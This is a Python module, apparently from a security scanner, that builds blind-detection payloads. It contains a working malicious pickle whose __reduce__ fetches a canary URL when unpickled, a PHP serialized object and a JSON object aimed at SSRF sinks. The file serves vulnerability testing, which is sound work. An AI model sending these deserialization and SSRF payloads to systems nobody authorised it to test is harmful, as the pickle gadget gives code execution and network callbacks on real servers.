"""
Payload generators for OAST-based blind detection.

Each generator embeds an out-of-band CANARY URL so a vulnerable sink that
deserializes / fetches it will call back to our listener (see oast/). That
callback is the proof — no visible response needed.

- python_pickle_oast: a real pickle whose __reduce__ calls urllib on the canary.
  (On a vulnerable unpickle() this performs the request. Only ever point it at a
  canary you control.)
- php_object_oast / phar-ish: a serialized string carrying the canary as a property.
- json_ssrf: a plain JSON object with the canary in a url field (SSRF-style sinks).
"""
from __future__ import annotations

import base64
import pickle
import urllib.request


class _PickleOAST:
    """When unpickled, fetches the canary URL."""
    def __init__(self, url):
        self.url = url

    def __reduce__(self):
        return (urllib.request.urlopen, (self.url,))


def python_pickle_oast(canary_url: str) -> str:
    """Base64-encoded pickle that calls back on deserialization."""
    return base64.b64encode(pickle.dumps(_PickleOAST(canary_url))).decode()


def php_object_oast(canary_url: str) -> str:
    """A PHP serialized stdClass carrying the canary (triggers SSRF-shaped gadgets)."""
    return f'O:8:"stdClass":1:{{s:3:"url";s:{len(canary_url)}:"{canary_url}";}}'


def json_ssrf(canary_url: str) -> str:
    return f'{{"url":"{canary_url}","callback":"{canary_url}"}}'


def generators() -> dict:
    return {
        "python_pickle": python_pickle_oast,
        "php_object": php_object_oast,
        "json": json_ssrf,
    }
